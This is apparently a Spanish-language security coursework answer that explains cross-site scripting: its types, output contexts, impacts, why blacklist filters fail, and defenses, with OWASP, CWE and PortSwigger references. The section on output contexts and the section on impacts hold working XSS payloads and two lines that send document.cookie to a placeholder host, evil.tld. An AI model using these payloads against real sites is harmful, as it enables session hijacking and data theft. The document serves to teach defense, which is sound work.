# Módulo 5 · Objetivo 1 — ¿Qué es XSS? (Tipos, contextos e impacto)

## Consigna
Investigar qué es una vulnerabilidad **XSS (Cross-Site Scripting)** y responder los 6 puntos planteados, con referencias de OWASP, CWE y PortSwigger.

---

## 1. Definición y víctima real

**XSS (Cross-Site Scripting)** es una vulnerabilidad en la que una aplicación web **incorpora datos no confiables en una página sin sanitizarlos ni codificarlos correctamente**, de modo que esos datos terminan ejecutándose como **código (normalmente JavaScript)** en el navegador de quien visita la página. En criollo: el atacante logra que **su** script corra dentro del sitio de la víctima, como si lo hubiera puesto el sitio.

**La víctima real es el *usuario* (el navegador de otro usuario), no el servidor.** El servidor es el *vehículo* —falla porque devuelve el dato sin escapar— pero el daño ocurre en el cliente: el script se ejecuta en la sesión, el dominio y los permisos de la víctima. Por eso XSS es un ataque **cliente a cliente mediado por el servidor**.

**¿Por qué se dice que el navegador "confía" en el script inyectado?** Por la **Same-Origin Policy**: el navegador le otorga a todo el código que viene de un origen (dominio) los mismos privilegios —acceso al DOM, a las cookies de ese dominio, a `localStorage`, a hacer peticiones autenticadas, etc.—. El navegador **no puede distinguir** entre el JavaScript legítimo que escribió el desarrollador y el JavaScript inyectado por el atacante: ambos llegan "dentro" de la misma página del mismo origen, así que **el navegador los trata con la misma confianza**. El script malicioso hereda toda la confianza que el usuario y el navegador le tienen al sitio legítimo.

---

## 2. Relación con OWASP A03:2021 (Injection) y CWE-79

- **OWASP Top 10 A03:2021 – Injection.** En la edición 2021 de OWASP, **XSS dejó de ser una categoría propia y se fusionó dentro de A03: Injection**. Esto reconoce que XSS es, conceptualmente, **una inyección más**: el mismo patrón que SQLi o la inyección de comandos (datos no confiables mezclados con código/instrucciones sin separación), pero con el **intérprete** siendo el **motor de render/JS del navegador** en lugar de la base de datos o la shell.
- **CWE-79 – *Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')*.** Es la definición canónica de la debilidad: la app **no neutraliza (escapa/codifica) correctamente** la entrada del usuario antes de ponerla en la página generada.

**¿Por qué es una inyección del lado del cliente?** Porque, a diferencia de SQLi (el intérprete afectado está en el servidor), en XSS **el intérprete que ejecuta el payload vive en el cliente**: es el navegador de la víctima el que parsea el HTML/JS inyectado y lo ejecuta. El servidor puede incluso "funcionar bien"; el efecto se materializa recién cuando el navegador renderiza la respuesta. Por eso se la clasifica como **inyección del lado del cliente**.

---

## 3. XSS Reflejado vs. Almacenado vs. basado en DOM

| Tipo | ¿Dónde se inyecta? | ¿El payload pasa por el servidor? | Cómo llega a la víctima |
|---|---|---|---|
| **Reflejado (Reflected)** | El payload viaja en la **petición** (query string, parámetro, formulario) y el servidor lo **"refleja"** en la respuesta inmediata. | **Sí** — va al servidor y vuelve en la misma respuesta, pero **no se almacena**. | La víctima debe abrir un **link/form preparado** por el atacante (phishing, mail, etc.). |
| **Almacenado (Stored/Persistente)** | El payload se **guarda en el servidor** (base de datos, archivo, etc.) y se sirve a **todo** el que vea ese contenido. | **Sí** — pasa por el servidor y **queda persistido**. | **Pasivo**: cualquier usuario que visite la página afectada lo ejecuta, sin link especial. Es el más grave. |
| **Basado en DOM (DOM-based)** | La inyección ocurre **enteramente en el cliente**: JS legítimo toma un dato de una *source* (p. ej. `location.hash`, `document.referrer`) y lo mete en un *sink* peligroso (`innerHTML`, `eval`, `document.write`) **sin escapar**. | **No necesariamente** — el payload puede **nunca llegar al servidor** (lo que va después de `#` no se envía). | La víctima abre una URL manipulada; el daño lo produce el **propio JS de la página**. |

**Ejemplos en una app de Bitsion (endpoints inventados):**

- **Reflejado** — buscador del portal interno:
  `GET /intranet/buscar?q=<payload>`. El servidor devuelve *"No se encontraron resultados para: `<payload>`"* sin escapar `q`. Un link `/intranet/buscar?q=<script>...</script>` enviado por mail a un empleado ejecuta el script en su sesión.
- **Almacenado** — comentarios en una ficha de ticket del sistema de soporte:
  `POST /soporte/ticket/123/comentario` guarda el cuerpo tal cual; al abrir el ticket (`GET /soporte/ticket/123`) se renderiza con `innerHTML`. Cualquier agente que abra el ticket ejecuta el payload del atacante.
- **DOM-based** — panel de dashboard que lee la pestaña activa del fragmento:
  `dashboard.html#tab=<payload>` y el JS hace `document.getElementById('panel').innerHTML = location.hash.substring(5)`. El valor nunca va al servidor, pero se ejecuta en el navegador.

---

## 4. Contextos de salida y payload para cada uno

El mismo dato no confiable es peligroso de forma **distinta según dónde caiga** en la página. Por eso la defensa (el escaping) **depende del contexto**. Al menos 5 contextos:

**a) Cuerpo HTML** — el dato se inserta entre tags (`<div>DATO</div>`).
```html
<img src=x onerror=alert(document.domain)>
```

**b) Atributo HTML** — el dato va dentro de un atributo (`<input value="DATO">`). Se rompe el atributo con una comilla:
```html
"><img src=x onerror=alert(1)>
```
o, sin cerrar el tag, inyectando un handler en el mismo atributo:
```html
" autofocus onfocus="alert(1)
```

**c) Contexto JavaScript** — el dato se escribe dentro de un `<script>` o de un string JS (`var nombre = "DATO";`). Se cierra el string y la sentencia:
```javascript
";alert(document.cookie);//
```
Si cae dentro de un bloque `<script>` directamente, incluso:
```html
</script><script>alert(1)</script>
```

**d) Contexto URL** — el dato alimenta un `href`/`src` (`<a href="DATO">`). Un esquema `javascript:` ejecuta al hacer clic:
```
javascript:alert(document.cookie)
```

**e) Contexto CSS** — el dato se mete en un `style` o en una hoja de estilo. Se puede exfiltrar datos o (en navegadores viejos) ejecutar `expression()`; hoy el abuso típico es robo de datos vía selectores/`url()`:
```css
x:expression(alert(1))            /* IE legacy */
background:url("https://evil.tld/?c="+document.cookie)
```

> La idea central: **no existe un "escape universal"**. Lo que es seguro en el cuerpo HTML (`&lt;`) no protege dentro de un atributo sin comillas, de un bloque JS ni de un `href`. Cada contexto exige su codificación propia (HTML entity, JS string/Unicode escaping, URL encoding, etc.).

---

## 5. Impactos reales (más allá del `alert`)

Un `alert(1)` es solo la **prueba de concepto**. Con control del JS en el origen de la víctima, el atacante puede:

1. **Robo de sesión / secuestro de cuenta.** Si la cookie de sesión es accesible por JS, `fetch('https://evil.tld/?c='+document.cookie)` la exfiltra y el atacante **se hace pasar por la víctima**. Incluso sin leer la cookie, puede robar **tokens de `localStorage`**, CSRF tokens del DOM, o claves de API visibles en la página.
2. **Acciones en nombre de la víctima (CSRF "perfecto").** El script corre **dentro de la sesión autenticada**, así que puede disparar peticiones legítimas: cambiar el mail/contraseña, transferir fondos, aprobar un ticket, crear un usuario admin. Como salen del propio navegador de la víctima con sus cookies, pasan todas las validaciones; incluso derrota a los tokens anti-CSRF porque el script los **lee del DOM** antes de enviarlos.
3. **Keylogging y captura de formularios.** Enganchando eventos (`addEventListener('keydown', ...)` o `input`) el atacante **registra todo lo que la víctima teclea** —usuario, contraseña, datos de tarjeta— y lo manda a su servidor.
4. **Phishing dentro del dominio legítimo.** El script puede **reescribir la página** (inyectar un formulario de login falso, un modal "tu sesión expiró, ingresá tu clave"). Como está en el **dominio real, con HTTPS y el candado válido**, la víctima no tiene señales de alerta: es un phishing imposible de distinguir del sitio verdadero.
5. (Extra) **Propagación tipo gusano** (en XSS almacenado en redes/plataformas), **minado**, **pivot hacia la red interna**, **defacement**.

**¿Por qué `HttpOnly` no elimina el riesgo?**
`HttpOnly` evita que **JavaScript lea la cookie** (`document.cookie`), lo que **mitiga el robo directo de la cookie de sesión** — y está muy bien ponerla. Pero **no detiene el XSS**: el script sigue ejecutándose en el origen de la víctima y puede hacer **todo lo demás** —peticiones autenticadas en su nombre, keylogging, phishing, robo de tokens de `localStorage` o del DOM, lectura de datos de la pantalla—. Es más: **no necesita robar la cookie**; el navegador la adjunta automáticamente en cada request que el propio script dispare. `HttpOnly` reduce una vía de explotación, **no la vulnerabilidad**.

---

## 6. Por qué filtrar `<script>` con lista negra no sirve

Una **lista negra** (bloquear `<script>`, o ciertas palabras) es una defensa inválida porque **XSS casi nunca necesita la etiqueta `<script>`**, y las listas negras son imposibles de completar: hay innumerables formas de ejecutar JS (manejadores de eventos, esquemas `javascript:`, SVG, etc.), más evasiones por mayúsculas/minúsculas, codificación, espacios/null bytes y anidamiento (`<scr<script>ipt>` → al quitar el `<script>` del medio queda `<script>`). La defensa correcta es **lista blanca + codificación según contexto** (output encoding), y para HTML rico un sanitizador probado (DOMPurify) y una **CSP**.

**Dos payloads que NO usan `<script>`:**

```html
<img src=x onerror="alert(document.cookie)">
```
```html
<svg onload="alert(document.domain)">
```
Otros equivalentes: `<body onload=...>`, `<iframe src="javascript:alert(1)">`, `<a href="javascript:alert(1)">clic</a>`, `<input autofocus onfocus=alert(1)>`, `<details open ontoggle=alert(1)>`.

---

## Defensa correcta (síntesis)
- **Output encoding según el contexto** de salida (HTML, atributo, JS, URL, CSS). Es la defensa primaria.
- **Validación por lista blanca** de la entrada (formato/tipo esperado), nunca lista negra.
- **Sanitización** con una librería probada (DOMPurify) cuando se debe permitir HTML.
- **Content Security Policy (CSP)** como capa de defensa en profundidad (limita de dónde se carga/ejecuta el script).
- **Cookies `HttpOnly`, `Secure`, `SameSite`** para reducir el impacto (no reemplazan lo anterior).
- **Frameworks modernos** (React, Angular) que autoescapan por defecto, evitando sinks peligrosos (`dangerouslySetInnerHTML`, `innerHTML`, `eval`).

## Referencias
- OWASP – Cross Site Scripting (XSS): https://owasp.org/www-community/attacks/xss/
- OWASP – XSS Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- OWASP Top 10 A03:2021 – Injection: https://owasp.org/Top10/A03_2021-Injection/
- CWE-79: https://cwe.mitre.org/data/definitions/79.html
- PortSwigger – Cross-site scripting: https://portswigger.net/web-security/cross-site-scripting
